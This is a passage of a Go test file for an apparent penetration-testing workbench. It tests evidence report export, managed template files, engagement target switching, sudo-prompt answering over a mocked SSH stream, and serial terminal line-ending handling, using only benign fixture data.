		HostID:       h2.ID,
		Category:     "Web",
		Title:        "Debug Route",
		Type:         core.EvidenceTypeText,
		Content:      "GET /debug -> 200 OK",
		Source:       "curl",
		CapturedAt:   ts,
		InReport:     true,
	}); err != nil {
		t.Fatalf("SaveEvidence ev-app failed: %v", err)
	}

	// 1. Reproducible Markdown compile
	md1, err := app.GenerateEvidenceReport(core.ReportExportRequest{
		EngagementID:            eng.ID,
		Format:                  core.ReportFormatMarkdown,
		IncludePortFindings:     true,
		IncludeUnlinkedEvidence: true,
	})
	if err != nil {
		t.Fatalf("GenerateEvidenceReport markdown failed: %v", err)
	}
	md2, err := app.GenerateEvidenceReport(core.ReportExportRequest{
		EngagementID:            eng.ID,
		Format:                  core.ReportFormatMarkdown,
		IncludePortFindings:     true,
		IncludeUnlinkedEvidence: true,
	})
	if err != nil {
		t.Fatalf("GenerateEvidenceReport markdown repeat failed: %v", err)
	}
	if md1.ContentSHA256 != md2.ContentSHA256 || md1.HostCount != 2 || md1.InternalExcluded != 1 {
		t.Fatalf("unexpected reproducibility or counts: %+v vs %+v", md1.ContentSHA256, md2.ContentSHA256)
	}

	// 2. Single-host HTML ExportToFile
	htmlOut := filepath.Join(t.TempDir(), "dc01.html")
	resFile, err := app.ExportEvidenceReportToFile(core.ReportExportRequest{
		EngagementID: eng.ID,
		HostID:       h1.ID,
		Format:       core.ReportFormatHTML,
	}, htmlOut)
	if err != nil {
		t.Fatalf("ExportEvidenceReportToFile failed: %v", err)
	}
	rawHTML, err := os.ReadFile(htmlOut)
	if err != nil {
		t.Fatalf("read exported HTML file: %v", err)
	}
	if !strings.Contains(string(rawHTML), "LDAP Signing Disabled") || strings.Contains(string(rawHTML), "APP01") {
		t.Fatalf("unexpected single-host HTML contents: %+v", resFile.FileName)
	}

	// 3. Batch SplitByHost export into directory
	batchDir := t.TempDir()
	batchRes, err := app.GenerateEvidenceReport(core.ReportExportRequest{
		EngagementID:            eng.ID,
		Format:                  core.ReportFormatMarkdown,
		SplitByHost:             true,
		IncludeUnlinkedEvidence: true,
		OutputDir:               batchDir,
	})
	if err != nil {
		t.Fatalf("batch SplitByHost export failed: %v", err)
	}
	if len(batchRes.WrittenFiles) != 3 {
		t.Fatalf("expected 2 host files + manifest.sha256, got %d", len(batchRes.WrittenFiles))
	}
}

func TestApp_ManagedFilesAndExternalTemplates(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_managed_files.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}
	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(context.Context, string, ...interface{}) {})
	app.ctx = context.Background()

	dir := t.TempDir()
	for _, id := range []string{
		"payload_templates",
		"snippet_chains",
		"command_snippets",
		"finding_templates",
		"evidence_templates",
		"report_templates",
		"staging_dir",
	} {
		target := dir
		if id != "staging_dir" {
			target = filepath.Join(dir, id+".json")
		}
		info, err := app.SetManagedFilePath(id, target)
		if err != nil {
			t.Fatalf("SetManagedFilePath(%s) failed: %v", id, err)
		}
		if !info.Exists {
			t.Fatalf("expected managed file %s to exist at %s", id, info.FilePath)
		}
	}

	// Custom Finding template persists to finding_templates.json
	if err := app.SaveFindingTemplateToFile(core.FindingItem{
		ID:          "tpl-find-redis",
		Title:       "Unauthenticated Redis Instance",
		Category:    "Database",
		Severity:    "high",
		Description: "Redis bound to 0.0.0.0 without AUTH.",
	}); err != nil {
		t.Fatalf("SaveFindingTemplateToFile failed: %v", err)
	}
	findings := app.GetFindingTemplates()
	foundRedis := false
	for _, f := range findings {
		if f.ID == "tpl-find-redis" {
			foundRedis = true
		}
	}
	if !foundRedis {
		t.Fatalf("expected saved finding template in GetFindingTemplates")
	}

	// Custom Report template populates GenerateEvidenceReport via TemplateID
	if err := app.SaveReportTemplateToFile(core.ReportTemplate{
		ID:                    "tpl-rep-custom-acme",
		Name:                  "ACME Custom Deliverable",
		TitlePrefix:           "ACME Quarterly Pentest",
		Author:                "Operator Alpha",
		Classification:        "STRICTLY CONFIDENTIAL",
		ExecutiveSummaryIntro: "Custom intro narrative for ACME report.",
		ConclusionText:        "Patch all external services within 14 days.",
	}); err != nil {
		t.Fatalf("SaveReportTemplateToFile failed: %v", err)
	}
	eng := core.Engagement{ID: "eng-managed-1", Name: "ACME Q4", Scope: "10.0.0.0/8", Timeframe: "2026-11"}
	if err := app.SaveEngagement(eng); err != nil {
		t.Fatalf("SaveEngagement failed: %v", err)
	}
	res, err := app.GenerateEvidenceReport(core.ReportExportRequest{
		EngagementID: eng.ID,
		Format:       core.ReportFormatMarkdown,
		TemplateID:   "tpl-rep-custom-acme",
	})
	if err != nil {
		t.Fatalf("GenerateEvidenceReport with TemplateID failed: %v", err)
	}
	for _, want := range []string{"ACME Quarterly Pentest", "Operator Alpha", "Custom intro narrative for ACME report.", "Patch all external services within 14 days."} {
		if !strings.Contains(res.Content, want) {
			t.Fatalf("expected compiled markdown report to include %q", want)
		}
	}

	// Reset defaults restores seeded report templates
	resetInfo, err := app.ResetManagedFileDefaults("report_templates")
	if err != nil {
		t.Fatalf("ResetManagedFileDefaults failed: %v", err)
	}
	if resetInfo.ItemCount < 4 {
		t.Fatalf("expected at least 4 seeded report templates after reset, got %d", resetInfo.ItemCount)
	}

	// External command snippet saves to command_snippets.json & resolves via ResolveSnippetTemplate
	if err := app.SaveSnippetToFile(core.Snippet{
		ID:               "ext-snip-1",
		Name:             "External Curl Check",
		Body:             "curl -I http://{{HOST}}:{{PORT=8080}}",
		Tags:             []string{"linux"},
		ConfirmBeforeRun: true,
	}); err != nil {
		t.Fatalf("SaveSnippetToFile failed: %v", err)
	}
	resolvedSnip, err := app.ResolveSnippetTemplate("ext-snip-1", "", map[string]string{"HOST": "10.0.0.5", "PORT": "8443"})
	if err != nil {
		t.Fatalf("ResolveSnippetTemplate on external snippet failed: %v", err)
	}
	if resolvedSnip != "curl -I http://10.0.0.5:8443" {
		t.Fatalf("unexpected resolved external snippet: %q", resolvedSnip)
	}

	allFiles, err := app.ListManagedFiles()
	if err != nil {
		t.Fatalf("ListManagedFiles failed: %v", err)
	}
	if len(allFiles) < 8 {
		t.Fatalf("expected at least 8 managed files in overview, got %d", len(allFiles))
	}
}

func TestApp_EngagementTargetContextAndPromotion_F36(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_eng_target.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, nil)
	app.ctx = context.Background()

	// Register a simulated local shell session
	localSessID := "local-test-session-1"
	app.mu.Lock()
	app.localSessions[localSessID] = nil
	app.mu.Unlock()

	// 1. Create primary target host & single-target engagement
	if err := app.SaveHost(core.HostRecord{
		ID:           "host-dc01",
		Label:        "DC01",
		Address:      "10.129.123.252",
		EngagementID: "eng-single-1",
	}); err != nil {
		t.Fatalf("SaveHost dc01 failed: %v", err)
	}
	if err := app.SaveEngagement(core.Engagement{
		ID:            "eng-single-1",
		Name:          "Internal DC01",
		Mode:          core.EngagementModeSingle,
		PrimaryHostID: "host-dc01",
		DefaultDomain: "corp.internal",
		IsActive:      true,
	}); err != nil {
		t.Fatalf("SaveEngagement single failed: %v", err)
	}

	// Local shell context should automatically resolve IP/HOST to active target IP instead of 127.0.0.1
	ctx1 := app.GetSnippetContext(localSessID)
	if ctx1.IP != "10.129.123.252" || ctx1.TargetIP != "10.129.123.252" {
		t.Fatalf("expected local shell IP/TargetIP=10.129.123.252, got IP=%q TargetIP=%q", ctx1.IP, ctx1.TargetIP)
	}
	if ctx1.Domain != "corp.internal" {
		t.Fatalf("expected Domain=corp.internal, got %q", ctx1.Domain)
	}
	if ctx1.TargetHost != "DC01" {
		t.Fatalf("expected TargetHost=DC01, got %q", ctx1.TargetHost)
	}

	// 2. Promote Single Target to Multi-Target Engagement
	promoted, err := app.PromoteEngagementToMultiTarget("eng-single-1")
	if err != nil {
		t.Fatalf("PromoteEngagementToMultiTarget failed: %v", err)
	}
	if promoted.Mode != core.EngagementModeMulti {
		t.Fatalf("expected multi mode after promotion, got %q", promoted.Mode)
	}
	if promoted.ActiveTargetHostID != "host-dc01" {
		t.Fatalf("expected primary target preserved as active target, got %q", promoted.ActiveTargetHostID)
	}

	// 3. Add a second host & structured IP ranges (including an excluded range)
	if err := app.SaveHost(core.HostRecord{
		ID:           "host-web01",
		Label:        "WEB01",
		Address:      "10.129.123.10",
		EngagementID: "eng-single-1",
	}); err != nil {
		t.Fatalf("SaveHost web01 failed: %v", err)
	}
	promoted.ScopeRanges = []core.TargetRange{
		{ID: "r-oos", Label: "Gateway", CIDR: "10.129.123.1", Excluded: true},
		{ID: "r-lan", Label: "Internal LAN", CIDR: "10.129.123.0/24"},
		{ID: "r-dmz", Label: "DMZ", CIDR: "10.129.124.0/24"},
	}
	if err := app.SaveEngagement(*promoted); err != nil {
		t.Fatalf("SaveEngagement updated ranges failed: %v", err)
	}

	// Switch active target to WEB01 and active range to DMZ
	updated, err := app.SetActiveEngagementTarget("eng-single-1", "host-web01", "r-dmz")
	if err != nil {
		t.Fatalf("SetActiveEngagementTarget failed: %v", err)
	}
	if updated.ActiveTargetHostID != "host-web01" || updated.ActiveRangeID != "r-dmz" {
		t.Fatalf("unexpected active target/range: %+v", updated)
	}

	ctx2 := app.GetSnippetContext(localSessID)
	if ctx2.IP != "10.129.123.10" || ctx2.TargetHost != "WEB01" || ctx2.TargetRange != "10.129.124.0/24" {
		t.Fatalf("unexpected local context after target/range switch: %+v", ctx2)
	}
}

func TestApp_TemplatesDirectoryPersistence_F33(t *testing.T) {
	tmpDir := t.TempDir()
	tmpVault := filepath.Join(tmpDir, "test_tpl_dir.vault")
	pathsFile := filepath.Join(tmpDir, "managed_paths.json")
	customTemplatesDir := filepath.Join(tmpDir, "my-synced-templates")

	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	app1 := NewAppWithDependencies(newFakeSshTransport(), nil, store, nil)
	app1.ctx = context.Background()
	app1.managedPathsFile = pathsFile

	// 1. Set shared templates directory once to load/initialize all 6 JSON stores
	files, err := app1.SetTemplatesDirectory(customTemplatesDir)
	if err != nil {
		t.Fatalf("SetTemplatesDirectory failed: %v", err)
	}

	jsonCount := 0
	for _, f := range files {
		if f.Kind == "json" {
			jsonCount++
			expectedPath := filepath.Join(customTemplatesDir, f.DefaultName)
			if f.FilePath != expectedPath {
				t.Errorf("expected %s path %q, got %q", f.ID, expectedPath, f.FilePath)
			}
			if !f.Exists {
				t.Errorf("expected %s to be initialized on disk at %q", f.ID, expectedPath)
			}
		}
	}
	if jsonCount != 6 {
		t.Fatalf("expected 6 JSON template stores, got %d", jsonCount)
	}
	if app1.GetTemplatesDirectory() != customTemplatesDir {
		t.Fatalf("expected GetTemplatesDirectory=%q, got %q", customTemplatesDir, app1.GetTemplatesDirectory())
	}

	// 2. Simulate full app restart with a fresh App instance pointing at the same persisted managed_paths.json
	app2 := NewAppWithDependencies(newFakeSshTransport(), nil, store, nil)
	app2.ctx = context.Background()
	app2.managedPathsFile = pathsFile
	app2.loadManagedPaths()

	if app2.GetTemplatesDirectory() != customTemplatesDir {
		t.Fatalf("expected persisted templatesDir %q after restart, got %q", customTemplatesDir, app2.GetTemplatesDirectory())
	}
	reloadedFiles, err := app2.ListManagedFiles()
	if err != nil {
		t.Fatalf("ListManagedFiles after restart failed: %v", err)
	}
	for _, f := range reloadedFiles {
		if f.Kind == "json" {
			expectedPath := filepath.Join(customTemplatesDir, f.DefaultName)
			if f.FilePath != expectedPath {
				t.Errorf("after restart expected %s path %q, got %q", f.ID, expectedPath, f.FilePath)
			}
		}
	}

	// 3. ResetTemplatesDirectory clears all 6 overrides and persists the reset
	if _, err := app2.ResetTemplatesDirectory(); err != nil {
		t.Fatalf("ResetTemplatesDirectory failed: %v", err)
	}
	if app2.GetTemplatesDirectory() != "" {
		t.Fatalf("expected empty templates directory after reset, got %q", app2.GetTemplatesDirectory())
	}

	app3 := NewAppWithDependencies(newFakeSshTransport(), nil, store, nil)
	app3.ctx = context.Background()
	app3.managedPathsFile = pathsFile
	app3.loadManagedPaths()
	if app3.GetTemplatesDirectory() != "" {
		t.Fatalf("expected empty persisted templates directory after reset+restart, got %q", app3.GetTemplatesDirectory())
	}
}







func TestApp_ChainSudoPasswordHelper_F16(t *testing.T) {
	ctx := context.Background()
	store := vault.NewStore(vault.StoreOptions{FilePath: filepath.Join(t.TempDir(), "chain-sudo.vault")})
	if err := store.Initialize(ctx, ""); err != nil {
		t.Fatalf("vault init: %v", err)
	}
	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, _ string, _ ...interface{}) {})
	defer app.shutdown(ctx)

	// Attach a fake SSH stream so WriteTerminal captures stdin bytes cleanly
	var stdinBuf bytes.Buffer
	sid := "sess-sudo-test"
	app.mu.Lock()
	app.activeStreams[sid] = &core.SshShellStreams{
		Stdin: nopWriteCloser{&stdinBuf},
	}
	app.mu.Unlock()

	if app.HasSessionSudoPassword(sid) {
		t.Fatalf("expected HasSessionSudoPassword=false before caching password")
	}

	// Explicit sudo password works even without cached password
	if err := app.AnswerSessionSudoPrompt(sid, "TempSudo#1", false); err != nil {
		t.Fatalf("AnswerSessionSudoPrompt explicit failed: %v", err)
	}
	if stdinBuf.String() != "TempSudo#1\n" {
		t.Fatalf("expected explicit password written with newline, got %q", stdinBuf.String())
	}

	// Caching session password enables useCached=true strictly inside Go memory
	stdinBuf.Reset()
	app.mu.Lock()
	app.sessionPasswords[sid] = "VaultCached#2"
	app.mu.Unlock()

	if !app.HasSessionSudoPassword(sid) {
		t.Fatalf("expected HasSessionSudoPassword=true after caching password")
	}
	if err := app.AnswerSessionSudoPrompt(sid, "", true); err != nil {
		t.Fatalf("AnswerSessionSudoPrompt cached failed: %v", err)
	}
	if stdinBuf.String() != "VaultCached#2\n" {
		t.Fatalf("expected cached password written with newline, got %q", stdinBuf.String())
	}
}

type nopWriteCloser struct{ *bytes.Buffer }

func (nopWriteCloser) Close() error { return nil }

type mockSerialPort struct {
	mu        sync.Mutex
	id        string
	cfg       core.SerialConfig
	written   bytes.Buffer
	failWrite bool
}

func (m *mockSerialPort) Read(_ []byte) (int, error)     { return 0, io.EOF }
func (m *mockSerialPort) Write(b []byte) (int, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	if m.failWrite {
		return 0, errors.New("usb device disconnected")
	}
	return m.written.Write(b)
}
func (m *mockSerialPort) Close() error              { return nil }
func (m *mockSerialPort) ID() string                { return m.id }
func (m *mockSerialPort) Config() core.SerialConfig { return m.cfg }
func (m *mockSerialPort) SetDTR(_ bool) error       { return nil }
func (m *mockSerialPort) SetRTS(_ bool) error       { return nil }
func (m *mockSerialPort) SendBreak() error          { return nil }

var _ serial.Port = (*mockSerialPort)(nil)

func TestApp_SerialWriteLineEndingLocalEchoAndLiveOptions_F23(t *testing.T) {
	var emitted []core.TerminalDataEvent
	app := NewApp()
	app.ctx = context.Background()
	app.emit = func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "terminal:data" && len(optionalData) > 0 {
			if ev, ok := optionalData[0].(core.TerminalDataEvent); ok {
				emitted = append(emitted, ev)
			}
		}
	}

	sid := "serial-test-1"
	mp := &mockSerialPort{
		id: sid,
		cfg: core.SerialConfig{
			Port:       "COM4",
			BaudRate:   115200,
			DataBits:   8,
			LineEnding: "crlf",
			LocalEcho:  true,
		},
	}
	app.mu.Lock()
	app.serialSessions[sid] = mp
	app.mu.Unlock()

	// 1. Default crlf translates bare \r to \r\n without doubling pasted \r\n, and emits LocalEcho=true.
	if err := app.WriteTerminal(sid, "AT\r"); err != nil {
		t.Fatalf("WriteTerminal cr: %v", err)
	}
	if err := app.WriteTerminal(sid, "ATI\r\n"); err != nil {
		t.Fatalf("WriteTerminal crlf paste: %v", err)
	}
	if err := app.WriteTerminal(sid, "x\x7f"); err != nil {
		t.Fatalf("WriteTerminal backspace: %v", err)
	}
	if got := mp.written.String(); got != "AT\r\nATI\r\nx\x7f" {
		t.Fatalf("unexpected wire bytes: %q", got)
	}
	if len(emitted) != 3 {
		t.Fatalf("expected 3 local echo events, got %d: %+v", len(emitted), emitted)
	}
	if !emitted[0].LocalEcho || emitted[0].Data != "AT\r\n" {
		t.Fatalf("unexpected echo[0]: %+v", emitted[0])
	}
	if !emitted[1].LocalEcho || emitted[1].Data != "ATI\r\n" {
		t.Fatalf("unexpected echo[1]: %+v", emitted[1])
	}
	if !emitted[2].LocalEcho || emitted[2].Data != "x\b \b" {
		t.Fatalf("unexpected echo[2]: %+v", emitted[2])
	}

	// 2. Write error must return error and must NOT emit local echo.
	mp.failWrite = true
	if err := app.WriteTerminal(sid, "fail\r"); err == nil {
		t.Fatal("expected WriteTerminal to return error on port write failure")
	}
	if len(emitted) != 3 {
		t.Fatalf("expected no echo event on failed write, got %d", len(emitted))
	}
	mp.failWrite = false

	// 3. Live option updates via SetSerialSessionOptions.
	if err := app.SetSerialSessionOptions(sid, false, "lf"); err != nil {
		t.Fatalf("SetSerialSessionOptions lf: %v", err)
	}
	mp.written.Reset()
	if err := app.WriteTerminal(sid, "AT\r"); err != nil {
		t.Fatalf("WriteTerminal lf: %v", err)
	}
	if got := mp.written.String(); got != "AT\n" {
		t.Fatalf("expected LF wire ending, got %q", got)
	}
	if len(emitted) != 3 {
		t.Fatalf("expected no echo when LocalEcho=false, got %d", len(emitted))
	}

	if err := app.SetSerialSessionOptions(sid, true, "cr"); err != nil {
		t.Fatalf("SetSerialSessionOptions cr: %v", err)
	}
	mp.written.Reset()
	if err := app.WriteTerminal(sid, "HELP\r\n"); err != nil {
		t.Fatalf("WriteTerminal cr: %v", err)
	}
	if got := mp.written.String(); got != "HELP\r" {
		t.Fatalf("expected CR wire ending, got %q", got)
	}
	if len(emitted) != 4 || !emitted[3].LocalEcho || emitted[3].Data != "HELP\r\n" {
		t.Fatalf("expected echoed HELP\\r\\n on screen even for CR wire ending, got %+v", emitted)
	}

	// Invalid line ending & unknown session rejected.
	if err := app.SetSerialSessionOptions(sid, false, "invalid"); err == nil {
		t.Fatal("expected invalid line ending to fail")
	}
	if err := app.SetSerialSessionOptions("serial-missing", false, "lf"); !errors.Is(err, core.ErrSessionNotFound) {
		t.Fatalf("expected ErrSessionNotFound for missing session, got %v", err)
	}
}
